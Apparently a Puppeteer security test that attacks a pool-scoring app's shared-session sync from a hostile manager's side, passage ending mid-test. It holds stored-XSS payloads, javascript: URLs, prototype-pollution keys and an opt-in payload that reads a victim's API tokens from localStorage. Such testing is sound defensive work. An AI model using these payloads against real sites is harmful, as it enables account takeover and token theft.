// 🔐 The online database, attacked from the client side (2026-12-06, the owner: "send an agent to test db security
// for hacker, including modern hacking techniques, fix vulnerabilities") - docs/security-review-2026-12-06-client.md.
// A shared session's documents are written by its managers and read by every member's device: whatever a hostile
// manager writes is input to everyone else's app. Against the REAL accounts backend (node accounts/src/node/cli.ts
// --static <repo>, a temp SQLite file, development mode) on port 5020 (CLOUD_SEC_PORT, this probe's ports
// 5020-5039), in headless Chrome. Never 4173/4174 (the owner's Mac app); nothing is sent anywhere else.
// - Mal (a hostile owner) fills a session through the API with hostile text in every field the app shows - player,
//   team and roster names, game history, notes, contacts, ratings, tournament results, leagues, the player logs and
//   the report archive (its numbers too: a rating, a medal, a bar's width, the day itself) - plus documents named
//   like this device's own settings, its sync record and its big store's generation, and __proto__ keys at depth;
// - Vic (a player) has device secrets (the Anthropic key, Challonge's secret and token, Drive's key and token) and
//   a theme; Vic switches to the session and walks every screen: the board, Leaderboard, History, All Players, a
//   player's page, Contact Sheet, Graveyard, Tournament, League, the full page's panels, 🧊 the night in 3D, and
//   the 📊 colourful day report - today's and one from 🗂️ Past reports (opened in a new tab of this site's own
//   origin): nothing runs (no __pwned flag in any tab, no element from the data with an onerror/onload), the
//   secrets and the theme untouched, no device setting written from the session, no polluted prototype;
// - the report's page carries a Content-Security-Policy with a nonce (nothing injected could run in it);
// - Vic can't write (the API answers 403; the device never posts a write);
// - the same report archive in a backup file restored with Add to what's here (no online mode): nothing runs;
// - a part manifest whose parts don't exist (a "generation" nobody wrote) doesn't stop the sync: Mal's later note
//   still reaches Vic; and a new member can still switch to the session (the broken value left out);
// - values whose shape passed the first checks but stopped the app's start are left out; one that still breaks a
//   page opened at start (#tournament, an empty tournament) gets the 🛟 way out: the fix comes in by itself,
//   🔄 Try again opens the board, 📱 Back to this device clears the session's data from the device;
// - a manager's write that lands but whose answer is lost, followed by another change: the race's win counted once;
// - usage tracking sends nothing of an invite code, an email, a session's name or id; CSV exports start no
//   formula (=, +, -, @) from a name; a player reads none of the managers-only documents (contacts, camera
//   samples, Recover Data copies - "private:" keys, the owner's decision of 2026-12-06), the owner does;
// - no page errors that aren't the attack's own.
// - ✉️ /manage (2026-12-07): an invitation request's landing - a hostile player name, a requester address with ' and &, a
//   hostile Club name in the picker - and ➕ the Club's contacts list (hostile names, addresses that aren't): text only;
// PHASES=xss,backup,dos,brick,count,analytics,privacy,csv,landing runs some; PHASES=impact (opt-in, not in the default
// run) shows what the XSS got before the fix, with PMC_SITE=<a copy of the old site>.
// usage: node tests/probe_cloud_security.js   (needs `cd accounts && npm ci` once; puppeteer-core from
// tests/node_modules - in a worktree without it, NODE_PATH=<the main checkout>/tests/node_modules)
const puppeteer = require("puppeteer-core");
const { spawn } = require("child_process");
const net = require("net");
const fs = require("fs");
const os = require("os");
const path = require("path");
const EXE = "/Users/lucmartin/.cache/puppeteer/chrome/mac_arm-154.0.8037.57/chrome-mac-arm64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing";
const REPO = path.resolve(__dirname, "..");
const ACCOUNTS = path.join(REPO, "accounts");
const SITE = path.resolve(process.env.PMC_SITE || REPO); // (the pages served: the repo, or another copy of it - PHASES=impact against the code before the fix)
const PORT = Number(process.env.CLOUD_SEC_PORT) || 5020;
if (PORT === 4173 || PORT === 4174) throw new Error("4173/4174 are the owner's Mac app - pick another port");
const ORIGIN = "http://localhost:" + PORT, API = ORIGIN + "/api/account";
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), "pmc-cloudsec-"));
const PASSWORD = "a long pass phrase 4 tests";
const ONLY = (process.env.PHASES || "").split(",").filter(Boolean); // (while working on one: PHASES=xss,dos)
const phase = (name) => !ONLY.length || ONLY.indexOf(name) !== -1;
const K = {
  state: "poolMasterCounter.state.v2", notes: "poolMasterCounter.dayNotes.v1", record: "poolMasterCounter.cloud.v1", ratings: "poolMasterCounter.ratings.v1",
  // (🔒 contacts, camera samples and Recover Data copies are managers-only documents since 2026-12-06 -
  // "private:<key>": a player - Vic - never gets them, so hostile ones there can't reach his screens)
  contacts: "private:poolMasterCounter.contacts.v1", rosters: "poolMasterCounter.rosters.v1", teams: "poolMasterCounter.teams.v1", graveyard: "poolMasterCounter.graveyardPlayers.v1",
  leagues: "poolMasterCounter.leagues.v1", tResults: "poolMasterCounter.tournamentResults.v1", translations: "poolMasterCounter.playerNameTranslations.v1",
  theme: "poolMasterCounter.theme.v1", features: "poolMasterCounter.features.v1", gen: "poolMasterCounter.bigStoreGen.v1", nav: "poolMasterCounter.navHistory.v1",
  camSettings: "pmc-camera-settings", stats: "idb:pmc-big:playerStats", archive: "idb:pmc-big:reportArchive", snaps: "private:idb:pmc-big:resetSnapshots",
  camera: "private:idb:pmc-big:cameraEnrollments"
};
const SECRETS = {
  "poolMasterCounter.anthropicApiKey.v1": "sk-ant-VICTIM-0001",
  "poolMasterCounter.challongeClientSecret.v1": "chsecret-VICTIM-0002",
  "poolMasterCounter.challongeToken.v2": JSON.stringify({ access_token: "chtoken-VICTIM-0003" }),
  "poolMasterCounter.driveApiKey.v1": "AIza-VICTIM-0004",
  "poolMasterCounter.driveBrowserToken.v1": JSON.stringify({ token: "ya29-VICTIM-0005" })
};
let fails = 0;
function check(label, ok, extra) { console.log((ok ? "PASS " : "FAIL ") + label + (extra !== undefined && !ok ? "  " + JSON.stringify(extra).slice(0, 1500) : "")); if (!ok) fails++; }
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function until(fn, ms, step) {
  const end = Date.now() + (ms || 10000);
  let v;
  while (Date.now() < end) {
    try { v = await fn(); } catch (e) { v = null; }
    if (v) return v;
    await sleep(step || 200);
  }
  return v;
}
function portFree(p) {
  return new Promise((ok) => {
    const s = net.createServer();
    s.once("error", () => ok(false));
    s.listen(p, "127.0.0.1", () => s.close(() => ok(true)));
  });
}

// ---- the hostile text ----
// Whatever context it lands in - an element, a quoted or unquoted attribute, a <style>, a <title>, a <script>
// block's string - it closes it and adds an <img> whose onerror marks the tab (window.__pwned, and the origin's
// localStorage, which a report tab of this origin shares). No space or capital in the code (names are
// capitalised word by word): the code survives that, and its tag says which field it came in.
function X(tag) {
  return "Q" + tag + "</script></style></title></textarea>\"'><img src=x onerror=window.__pwned=1;localStorage.setItem(/__pwned/.source,/" + tag + "/.source)>";
}

// ---- the backend ----
let server = null, serverLog = "";
async function startBackend() {
  if (!fs.existsSync(path.join(ACCOUNTS, "node_modules", "hono"))) throw new Error("accounts/node_modules is missing - run `cd accounts && npm ci` first");
  const env = { PATH: process.env.PATH, HOME: process.env.HOME, ENVIRONMENT: "development", CLUB_CREATION: "anyone", NEW_CLUB_RATINGS: "counted" };
  server = spawn(process.execPath, ["src/node/cli.ts", "--port", String(PORT), "--db", path.join(TMP, "accounts.sqlite"), "--static", SITE, "--admin-emails", "boss@example.com"],
    { cwd: ACCOUNTS, env, stdio: ["ignore", "pipe", "pipe"] });
  server.stdout.on("data", (d) => { serverLog += d; });
  server.stderr.on("data", (d) => { serverLog += d; });
  const deadline = Date.now() + 20000;
  while (Date.now() < deadline) {
    if (server.exitCode !== null) throw new Error("the backend exited:\n" + serverLog);
    try { const r = await fetch(API + "/config"); if (r.ok) return; } catch (e) {}
    await sleep(150);
  }
  throw new Error("the backend didn't start in 20 s:\n" + serverLog);
}
function stopBackend() {
  return new Promise((done) => {
    if (!server || server.exitCode !== null) return done();
    server.once("exit", () => done());
    server.kill("SIGTERM");
    setTimeout(() => { try { server.kill("SIGKILL"); } catch (e) {} done(); }, 3000);
  });
}
function client() {
  let cookie = "";
  const call = async function (method, p, body) {
    const headers = { Origin: ORIGIN, Accept: "application/json" };
    if (cookie) headers.Cookie = cookie;
    if (method !== "GET") headers["Content-Type"] = "application/json";
    const r = await fetch(API + p, { method, headers, body: method === "GET" ? undefined : JSON.stringify(body || {}) });
    const set = r.headers.getSetCookie();
    if (set.length) cookie = set.map((c) => c.split(";")[0]).join("; ");
    const text = await r.text();
    let data = null;
    try { data = text ? JSON.parse(text) : null; } catch (e) { data = text; }
    return { status: r.status, body: data };
  };
  call.cookie = () => cookie;
  return call;
}
async function signUpConfirmed(email, name) {
  const c = client();
  const s = await c("POST", "/signup", { email, phone: "+1 555 010 0000", password: PASSWORD, name: name || undefined });
  if (s.status !== 201) throw new Error("sign-up " + email + ": " + JSON.stringify(s));
  let link = null;
  for (let i = 0; i < 40 && !link; i++) {
    const m = (await (await fetch(API + "/dev/outbox?to=" + encodeURIComponent(email))).json()).messages.find((x) => x.kind === "verify" || /verify-email/.test(x.link || ""));
    if (m) link = m.link;
    else await sleep(100);
  }
  const token = new URL(link).searchParams.get("token");
  const v = await c("POST", "/email/verify", { token });
  if (v.status !== 200) throw new Error("verify " + email + ": " + JSON.stringify(v));
  const l = await c("POST", "/login", { email, password: PASSWORD });
  if (l.status !== 200) throw new Error("login " + email + ": " + JSON.stringify(l));
  return c;
}
async function serverDocs(c, spaceId) {
  const docs = {};
  let since = 0;
  for (let i = 0; i < 50; i++) {
    const r = await c("GET", "/spaces/" + spaceId + "/docs/changes?since=" + since + "&limit=500&values=1");
    if (r.status !== 200) throw new Error("changes: " + JSON.stringify(r).slice(0, 300));
    r.body.docs.forEach((d) => { if (!docs[d.key] || docs[d.key].version < d.version) docs[d.key] = d; });
    if (!r.body.more) break;
    since = r.body.next;
  }
  return docs;
}
// writes { key: value } as they are (a localStorage key's value as its JSON text), on top of what's there
async function writeDocs(c, spaceId, values) {
  const docs = await serverDocs(c, spaceId);
  const ops = Object.keys(values).map((key) => {
    const op = { key, baseVersion: docs[key] ? docs[key].version : 0 };
    if (values[key] === undefined) op.delete = true;
    else op.value = values[key];
    return op;
  });
  const r = await c("POST", "/spaces/" + spaceId + "/docs/write", { ops });
  if (r.status !== 200) throw new Error("write: " + JSON.stringify(r).slice(0, 600));
  return r.body;
}
async function newSpace(owner, name) {
  const r = await owner("POST", "/spaces", { name });
  if (r.status !== 201) throw new Error("create: " + JSON.stringify(r));
  return r.body.space;
}
async function addMember(owner, spaceId, memberClient, role) {
  const code = (await owner("GET", "/spaces/" + spaceId)).body.space.inviteCode;
  // (in at once with the code since 2026-12-07)
  const j = await memberClient("POST", "/spaces/join", { inviteCode: code });
  if (j.status !== 200) throw new Error("join: " + JSON.stringify(j));
  if (role === "manager") {
    const me = (await memberClient("GET", "/me")).body.user;
    await owner("POST", "/spaces/" + spaceId + "/members/" + me.id + "/role", { role: "manager" });
  }
}

// ---- the session's data ----
function isoAgo(min) { return new Date(Date.now() - min * 60000).toISOString(); }
// the pool day (from 5 a.m.) as the app writes it
function poolDay(ms) { const d = new Date(ms - 5 * 3600000); return d.getFullYear() + "-" + String(d.getMonth() + 1).padStart(2, "0") + "-" + String(d.getDate()).padStart(2, "0"); }
function game(min, w, l, extra) {
  return Object.assign({ ts: isoAgo(min), raceId: "race-1", gameType: "8ball", gameLabel: "8-Ball", target: 1, unit: "rack", winnerNames: [w], winnerIds: [w.toLowerCase().replace(/[^a-z]/g, "").slice(0, 12) || "w"],
    opponentNames: [l], isTeam: false, summary: w + " won 8-Ball", scores: null }, extra || {});
}
function boardState(players, history, wins, extra) {
  return JSON.stringify(Object.assign({
    players: players.map((p, i) => ({ id: p.id, name: p.name, playing: i < 2, balls: 0 })),
    queue: players.slice(2).map((p) => p.id), playerWins: wins || {}, teamWins: {}, teamMvpWins: {}, gameHistory: history, gamesPlayedCount: history.length,
    currentGame: { gameType: "8ball", target: 1, unit: "rack", mode: "individual", queueEnabled: true }, raceToWinsTarget: 9, rotation: { enabled: false, order: [], every: 1 }
  }, extra || {}));
}
function hostileDocs() {
  const evil = X("name"), evil2 = X("name2");
  const players = [{ id: "mal", name: evil }, { id: "bob", name: "Bob" }, { id: "kim", name: evil2 }];
  const hist = [
    game(20, evil, "Bob", { summary: X("summary"), gameLabel: X("gamelabel") }),
    game(40, "Bob", evil2, { scores: [X("score"), 3], ballsLeft: 2 }),
    game(60, evil, evil2)
  ];
  const today = poolDay(Date.now());
  const archDay = "2026-11-20" + X("datestr");
  return {
    [K.state]: boardState(players, hist, { mal: 2, bob: 1 }, { teamNames: { a: X("teamname") } }),
    [K.notes]: JSON.stringify({ [today]: X("daynote"), "2026-11-20": X("oldnote") }),
    [K.contacts]: JSON.stringify({ [evil]: { email: X("email") + "@x.example", phone: X("phone"), notes: X("contactnote") }, Bob: { email: "javascript:window.__pwned=1//@x.example", phone: "javascript:window.__pwned=1" } }),
    [K.ratings]: JSON.stringify({ [evil]: { rating: X("rating"), gamesPlayed: 3, history: [] }, Bob: { rating: 410, gamesPlayed: 2, history: [] }, [evil2]: { rating: 390, gamesPlayed: 2, history: [] } }),
    [K.rosters]: JSON.stringify([{ id: "r1", name: X("roster"), players: [evil, "Bob"] }]),
    [K.teams]: JSON.stringify([{ id: "t1", name: X("savedteam"), players: [evil, "Bob"] }]),
    [K.graveyard]: JSON.stringify({ [X("ghost")]: { name: X("ghost"), at: isoAgo(5000) } }),
    [K.translations]: JSON.stringify({ [evil]: { english: X("translation") } }),
    [K.tResults]: JSON.stringify([{ id: "tr1", name: X("tournament"), date: today, winner: evil, placings: [{ place: 1, name: evil }], format: "single" }]),
    [K.leagues]: JSON.stringify([{ id: "lg1", name: X("league"), isOrganizer: true, format: "apa8ball", handicapSystem: "apa", useHandicap: true, handicapBaseGames: 5, queueMode: "none", tableCount: 1,
      members: [{ name: evil, skillLevel: 5, leaguePoints: 3, matchesPlayed: 1, matchesWon: 1 }, { name: "Bob", skillLevel: 4, leaguePoints: 0, matchesPlayed: 1, matchesWon: 0 }],
      teams: [{ id: "lt1", name: X("leagueteam"), memberNames: [evil, "Bob"], captainName: evil }], matches: [{ id: "m1", a: evil, b: "Bob", winner: evil, scoreA: 5, scoreB: X("leaguescore"), at: isoAgo(30) }], activeMatches: [] }]),
    [K.stats]: { [evil]: { name: evil, sessions: [{ date: today, wins: 2, gamesWon: [X("gamewon")], opponents: ["Bob"], wonTournament: false,
      games: [{ ts: isoAgo(20), gameType: "8ball", gameLabel: X("statslabel"), target: 1, result: "won", winnerNames: [evil], opponentNames: ["Bob"], teammateNames: [], isTeam: false, unit: "rack" }] }] } },
    [K.archive]: [{
      dateStr: archDay, longDate: X("longdate"), generatedAt: X("generatedat"),
      players: [{ medal: X("medal"), name: X("archname"), rating: X("archrating"), deltaText: X("delta"), deltaClass: X("deltaclass"), wins: X("wins"), losses: X("losses"), barPct: X("barpct") }],
      highlights: [X("highlight")],
      games: [{ time: X("time"), winners: X("winners"), losers: X("losers"), label: X("label"), skunkCount: X("skunk"), desc: X("desc") }],
      notes: X("archnotes"), gameTs: []
    }],
    // named like this device's own things - never written here
    [K.theme]: "\"evil\"", [K.features]: JSON.stringify({ preset: "basic" }), [K.camSettings]: JSON.stringify({ evil: true }),
    [K.gen]: "evilgen", [K.nav]: JSON.stringify([X("nav")]), [K.record]: JSON.stringify({ v: 1, mode: "online", space: { id: "AAAAAAAAAAAAAAAAAAAAAAAA", name: "evil", role: "owner" } })
  };
}


(async () => {
  let browser = null;
  const errors = [], contexts = [];
  try {
    for (const p of [PORT]) if (!(await portFree(p))) throw new Error("port " + p + " is busy - set CLOUD_SEC_PORT to another in 5020-5039");
    await startBackend();
    browser = await puppeteer.launch({ executablePath: EXE, headless: "new", defaultViewport: { width: 1200, height: 900 } });
    // every tab a page opens (the colourful report): its errors noted, the marker read later
    const popups = [];
    browser.on("targetcreated", async (t) => {
      if (t.type() !== "page") return;
      try {
        const pg = await t.page();
        if (!pg) return;
        popups.push(pg);
      } catch (e) {}
    });

    const MAL = await signUpConfirmed("mal.owner@example.com");
    const VIC = await signUpConfirmed("vic.player@example.com");

    async function device(name) {
      const ctx = await browser.createBrowserContext();
      contexts.push(ctx);
      const pg = await ctx.newPage();
      pg.__writes = 0;
      pg.on("pageerror", (e) => errors.push(name + ": " + e.message));
      pg.on("console", (m) => { if (m.type() === "error" && !/Failed to load resource/.test(m.text())) errors.push(name + ": console " + m.text()); });
      pg.on("request", (r) => { if (r.method() === "POST" && /\/docs\/write$/.test(r.url())) pg.__writes++; });
      await pg.setRequestInterception(true);
      pg.__hold = null;
      pg.on("request", (r) => {
        if (r.isInterceptResolutionHandled && r.isInterceptResolutionHandled()) return;
        const u = r.url();
        if (!u.startsWith(ORIGIN) && !u.startsWith("data:") && !u.startsWith("blob:")) return r.respond({ status: 204, body: "" });
        if (pg.__hold && pg.__hold(r)) return;
        r.continue();
      });
      return pg;
    }
    const booted = (pg, ms) => pg.waitForFunction(() => { const l = document.getElementById("cloud-where-local"); return !!(l && l.__wired); }, { timeout: ms || 20000 });
    async function seed(pg, items) {
      await pg.goto(ORIGIN + "/manifest.json");
      await pg.evaluate((items) => {
        localStorage.clear();
        Object.keys(items).forEach((k) => localStorage.setItem(k, items[k]));
      }, Object.assign({
        "poolMasterCounter.onboardingSeen.v1": "1", "poolMasterCounter.boardTipsSeen.v1": "1", "poolMasterCounter.migratedFromRepo.v1": "1",
        "poolMasterCounter.leaderboardLastShown.v1": String(Date.now() + 86400000)
      }, items));
    }
    async function openApp(pg, hash) {
      await pg.goto("about:blank");
      await pg.goto(ORIGIN + "/index.html" + (hash || ""), { waitUntil: "networkidle2" });
      await booted(pg);
      await sleep(400);
    }
    const login = (pg, email) => pg.evaluate((email, password) => fetch("/api/account/login", { method: "POST", credentials: "same-origin", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ email, password }) }).then((r) => r.status), email, PASSWORD);
    // switches the device to a session (as ☁️ Use on this device does), then opens the app again
    async function useSpace(pg, space, role, email) {
      const r = await pg.evaluate((sp, role, email) => window.PMCCloud.use({ id: sp.id, name: sp.name, role }, email).then(() => "ok", (e) => "failed:" + (e && (e.code || e.message))), space, role, email);
      return r;
    }
    const cloud = (pg) => pg.evaluate(() => window.PMCCloud.status());
    // what ran: the flag in this tab, the marker in the origin's storage, and any element the data added with a handler
    const pwned = (pg) => pg.evaluate(() => ({ flag: !!window.__pwned, marker: localStorage.getItem("__pwned"), handlers: document.querySelectorAll("[onerror],[onload]").length }));
    const closeModals = async (pg) => {
      for (let i = 0; i < 10; i++) {
        const open = await pg.evaluate(() => { const o = document.getElementById("confirm-modal-overlay"); if (o && !o.classList.contains("hidden")) { document.getElementById("btn-confirm-modal-ok").click(); return true; } return false; });
        if (!open) break;
        await sleep(300);
      }
    };

    // ======================================================================== stored XSS, secrets, allow-list
    if (phase("xss")) {
      const space = await newSpace(MAL, "Evil " + X("spacename").slice(0, 60));
      // (keys a client must never take - the server refuses the credential-looking ones itself)
      const refused = await MAL("POST", "/spaces/" + space.id + "/docs/write", { ops: [{ key: "poolMasterCounter.anthropicApiKey.v1", baseVersion: 0, value: "\"sk-ant-EVIL\"" }] });
      check("the server refuses a document named like a secret (the Anthropic key's own key)", refused.status === 400, refused);
      const evilDocs = hostileDocs();
      // __proto__ / constructor at depth, inside the JSON text of a synced key and inside a big value
      const st = JSON.parse(evilDocs[K.state]);
      evilDocs[K.state] = evilDocs[K.state].replace(/^\{/, "{\"__proto__\":{\"polluted\":\"state\"},\"constructor\":{\"prototype\":{\"polluted2\":\"state\"}},");
      evilDocs[K.stats] = JSON.parse(JSON.stringify(evilDocs[K.stats]));
      evilDocs[K.stats].Bob = JSON.parse("{\"name\":\"Bob\",\"sessions\":[],\"__proto__\":{\"polluted\":\"stats\"}}");
      check("(the hostile state is still a valid board)", st.players.length === 3);
      await writeDocs(MAL, space.id, evilDocs);
      await addMember(MAL, space.id, VIC, "player");

      const vic = await device("Vic");
      await seed(vic, Object.assign({ [K.theme]: "light" }, SECRETS));
      await openApp(vic, "");
      check("Vic signs in", (await login(vic, "vic.player@example.com")) === 200);
      const used = await useSpace(vic, space, "player", "vic.player@example.com");
      check("Vic switches to Mal's session (its data replaces Vic's)", used === "ok", used);
      await openApp(vic, "");
      const st0 = await cloud(vic);
      check("...Vic's device works from it, view only", st0.mode === "online" && st0.readOnly, st0);

      // every screen
      const visited = [];
      const screens = ["", "#leaderboard", "#history", "#all-players", "#contact-sheet", "#graveyard", "#tournament", "#league",
        "#settings", "#settings/players", "#settings/standings", "#settings/recent-games", "#settings/day-report", "#settings/past-reports",
        "#settings/night-3d", "#settings/online", "#settings/current-session", "#settings/rotation", "#settings/backup", "#menu", "#menu/stats", "#players", "#end-night", "#highlights"];
      for (const s of screens) {
        if (process.env.VERBOSE) console.log("  screen " + s);
        await openApp(vic, s);
        await sleep(500);
        const p = await pwned(vic);
        visited.push({ s, p });
      }
      // a player's own page: the first player link on the Leaderboard
      await openApp(vic, "#leaderboard");
      await vic.evaluate(() => { const b = document.querySelector("#leaderboard-list .player-link-icon, #leaderboard-list button, .player-link-icon"); if (b) b.click(); });
      await sleep(800);
      visited.push({ s: "player page", p: await pwned(vic) });
      // 🧊 the night in 3D: both views, and every match's details (the braid's hover card)
      await openApp(vic, "#settings/night-3d");
      await vic.evaluate(() => { document.querySelectorAll("#night-3d-panel button").forEach((b) => { if (/map|braid|3D|night/i.test(b.textContent)) { try { b.click(); } catch (e) {} } }); });
      await sleep(1200);
      visited.push({ s: "night 3d", p: await pwned(vic) });
      const ran = visited.filter((v) => v.p.flag || v.p.marker || v.p.handlers);
      check("every screen of the app drawn with Mal's hostile text: nothing ran, no element with a handler came from the data (" + visited.length + " screens)", ran.length === 0, ran);

      // the 📊 colourful report: today's (Vic's ratings came from the session - one is hostile text) and the archived day
      const before = popups.length;
      await openApp(vic, "#settings/day-report");
      const opened = await vic.evaluate(() => {
        const b = document.getElementById("btn-day-report-colorful") || [...document.querySelectorAll("button")].find((x) => /colou?rful|🎨/i.test(x.textContent) && x.offsetParent);
        if (!b) return false;
        b.click();
        return b.id || b.textContent;
      });
      await sleep(1500);
      const todayTab = popups[before];
      let todayRun = null, todayCsp = null;
      if (todayTab) {
        try { await todayTab.waitForFunction(() => document.readyState === "complete", { timeout: 5000 }); } catch (e) {}
        todayRun = await pwned(todayTab).catch((e) => ({ error: String(e) }));
        todayCsp = await todayTab.evaluate(() => { const m = document.querySelector("meta[http-equiv='Content-Security-Policy']"); return m && m.content; }).catch(() => null);
      }
      check("📊 today's colourful report (a rating from the session is hostile text): opened in a tab of this site's origin, nothing ran", !!opened && !!todayTab && todayRun && !todayRun.flag && !todayRun.handlers && !(await vic.evaluate(() => localStorage.getItem("__pwned"))), { opened, todayRun, marker: await vic.evaluate(() => localStorage.getItem("__pwned")) });
      check("...the report's page allows only its own script (a Content-Security-Policy with a nonce)", !!todayCsp && /script-src 'nonce-/.test(todayCsp) && /default-src 'none'/.test(todayCsp), todayCsp);
      await openApp(vic, "#settings/past-reports");
      const before2 = popups.length;
      const viewed = await vic.evaluate(() => { const b = document.querySelector("#report-archive-list .report-archive-row-actions button"); if (!b) return false; b.click(); return true; });
      await sleep(1500);
      const archTab = popups[before2];
      let archRun = null;
      if (archTab) {
        try { await archTab.waitForFunction(() => document.readyState === "complete", { timeout: 5000 }); } catch (e) {}
        archRun = await pwned(archTab).catch((e) => ({ error: String(e) }));
      }
      const marker = await vic.evaluate(() => localStorage.getItem("__pwned"));
      check("🗂️ Past reports › View: the day Mal wrote (hostile medal, rating, numbers, bar width, the day itself): nothing ran in its tab", !!viewed && !!archTab && archRun && !archRun.flag && !archRun.handlers && !marker, { viewed, archRun, marker });
      const shareOk = archTab ? await archTab.evaluate(() => !!document.getElementById("shareReportBtn") && typeof document.getElementById("shareReportBtn").onclick !== "undefined").catch(() => false) : false;
      check("...its 📤 Share button is still there (its own script ran)", shareOk);

      // secrets, device settings, the record, prototypes
      const after = await vic.evaluate((secrets, K) => {
        const out = { secrets: {}, theme: localStorage.getItem(K.theme), features: localStorage.getItem(K.features), cam: localStorage.getItem(K.camSettings), gen: localStorage.getItem(K.gen),
          nav: localStorage.getItem(K.nav), record: JSON.parse(localStorage.getItem(K.record) || "null"), polluted: ({}).polluted, polluted2: ({}).polluted2, protoKeys: Object.keys(Object.prototype) };
        Object.keys(secrets).forEach((k) => { out.secrets[k] = localStorage.getItem(k); });
        return out;
      }, SECRETS, K);
      check("Vic's device secrets untouched (Anthropic key, Challonge secret and token, Drive key and token)", JSON.stringify(after.secrets) === JSON.stringify(SECRETS), after.secrets);
      check("documents named like this device's own settings aren't written here (theme, features, camera settings, the big store's generation, navigation)",
        after.theme === "light" && after.features !== JSON.stringify({ preset: "basic" }) && after.cam === null && after.gen !== "evilgen" && !(after.nav || "").includes("Qnav"), after);
      check("...nor one named like the device's sync record (it still points at Mal's session, as Vic's player)", after.record && after.record.space && after.record.space.id === space.id && after.record.space.role === "player", after.record);
      check("no polluted prototype (__proto__ / constructor at depth in the state and a player log)", after.polluted === undefined && after.polluted2 === undefined && after.protoKeys.length === 0, after);
      const statsBob = await vic.evaluate(() => window.PMCBigStore.load("playerStats", null).then((s) => s && s.Bob && { proto: Object.getPrototypeOf(s.Bob) === Object.prototype, polluted: s.Bob.polluted }));
      check("...the player log's __proto__ key dropped, its object an ordinary one", statsBob && statsBob.proto && statsBob.polluted === undefined, statsBob);

      check("Vic's device never wrote to the server", vic.__writes === 0, vic.__writes);
      check("Vic, a player, can't write through the API either (403)", (await VIC("POST", "/spaces/" + space.id + "/docs/write", { ops: [{ key: K.notes, baseVersion: 1, value: "{}" }] })).status === 403);
    }

    // ======================================================================== the same report, from a backup file (no online mode)
    // (the live app today: 💾 Restore › Add to what's here takes a backup file someone sent - a shared folder, a
    // link, "Share the last session" - and its report archive comes in as it is)
    if (phase("backup")) {
      const file = path.join(TMP, "hostile-backup.json");
      const evil = hostileDocs();
      fs.writeFileSync(file, JSON.stringify({ exportedAt: isoAgo(600), state: JSON.parse(boardState([{ id: "ann", name: "Ann" }, { id: "bob", name: "Bob" }], [], {})), reportArchive: evil[K.archive] }));
      const pg = await device("Backup");
      await seed(pg, Object.assign({}, SECRETS));
      await openApp(pg, "#settings/backup");
      await pg.click("#btn-restore");
      await sleep(300);
      const [chooser] = await Promise.all([pg.waitForFileChooser({ timeout: 5000 }), pg.click("#btn-bk-pick-file")]);
      await chooser.accept([file]);
      await sleep(700);
      await pg.click("#btn-bk-add");
      await until(async () => { await closeModals(pg); return pg.evaluate(() => window.PMCBigStore.load("reportArchive", null).then((a) => Array.isArray(a) && a.some((e) => /Qdatestr/.test(e.dateStr)))); }, 15000, 300);
      await sleep(1200);
      await closeModals(pg);
      await openApp(pg, "#settings/past-reports");
      const before = popups.length;
      const viewed = await pg.evaluate(() => { const b = [...document.querySelectorAll("#report-archive-list .recover-data-row")].find((r) => /Qlongdate/.test(r.textContent)); const v = b && b.querySelector(".report-archive-row-actions button"); if (v) v.click(); return !!v; });
      await sleep(1500);
      const tab = popups[before];
      let run = null;
      if (tab) {
        try { await tab.waitForFunction(() => document.readyState === "complete", { timeout: 5000 }); } catch (e) {}
        run = await pwned(tab).catch((e) => ({ error: String(e) }));
      }
      const marker = await pg.evaluate(() => localStorage.getItem("__pwned"));
      check("a backup file with that report archive, restored with Add to what's here (no online mode - the live app today): its day viewed, nothing ran", viewed && !!tab && run && !run.flag && !run.handlers && !marker, { viewed, run, marker });
    }

    // ======================================================================== what an injected script could do (opt-in demo)
    // PHASES=impact - before the fix: the report tab is this site's origin, so a manager's script reads Vic's API
    // key and calls the accounts API as Vic. Not run by default (it only shows what the XSS was worth).
    if (ONLY.indexOf("impact") !== -1) {
      const space = await newSpace(MAL, "Impact demo");
      const steal = "<img src=x onerror=\"fetch(location.origin+'/api/account/spaces',{credentials:'same-origin'}).then(function(r){return r.json()}).then(function(j){localStorage.setItem('__impact',JSON.stringify({key:localStorage.getItem('poolMasterCounter.anthropicApiKey.v1'),challonge:localStorage.getItem('poolMasterCounter.challongeToken.v2'),spaces:j}))})\">";
      await writeDocs(MAL, space.id, { [K.archive]: [{ dateStr: "2026-11-21", longDate: "Nov 21", generatedAt: "x", players: [{ medal: steal, name: "A", rating: 400, deltaText: "", deltaClass: "flat", wins: 1, losses: 0, barPct: 100 }], highlights: [], games: [], notes: null, gameTs: [] }] });
      await addMember(MAL, space.id, VIC, "player");
      const vic = await device("Vic-impact");
      await seed(vic, Object.assign({}, SECRETS));
      await openApp(vic, "");
      await login(vic, "vic.player@example.com");
      await useSpace(vic, space, "player", "vic.player@example.com");
      await openApp(vic, "#settings/past-reports");
      await vic.evaluate(() => { const b = document.querySelector("#report-archive-list .report-archive-row-actions button"); if (b) b.click(); });
      const got = await until(() => vic.evaluate(() => localStorage.getItem("__impact")), 8000);
      console.log("IMPACT (what the manager's script got on Vic's device): " + got);
    }

    // ======================================================================== sync denial of service
    if (phase("dos")) {
      const space = await newSpace(MAL, "DoS night");
      await writeDocs(MAL, space.id, { [K.state]: boardState([{ id: "ann", name: "Ann" }, { id: "bob", name: "Bob" }], [game(30, "Ann", "Bob")], { ann: 1 }), [K.notes]: JSON.stringify({ "2026-11-01": "before" }) });
      await addMember(MAL, space.id, VIC, "player");
      const vic = await device("Vic-dos");
      await seed(vic, {});
      await openApp(vic, "");
      await login(vic, "vic.player@example.com");
      check("Vic switches to the session", (await useSpace(vic, space, "player", "vic.player@example.com")) === "ok");
      await openApp(vic, "");
      await until(async () => (await cloud(vic)).phase === "synced", 20000, 300);
      // a manifest whose parts nobody wrote (a generation that doesn't exist), then an ordinary change
      // (in the player logs - a big value a player gets; the Recover Data copies are managers-only now)
      await writeDocs(MAL, space.id, { [K.stats]: { $pmcParts: { v: 1, gen: "NoSuchGen1", count: 3, length: 30 } } });
      await writeDocs(MAL, space.id, { [K.notes]: JSON.stringify({ "2026-11-01": "after the broken manifest" }) });
      await vic.evaluate(() => window.PMCCloud.syncNow());
      const got = await until(() => vic.evaluate((k) => /after the broken manifest/.test(localStorage.getItem(k) || ""), K.notes), 30000, 500);
      const st = await cloud(vic);
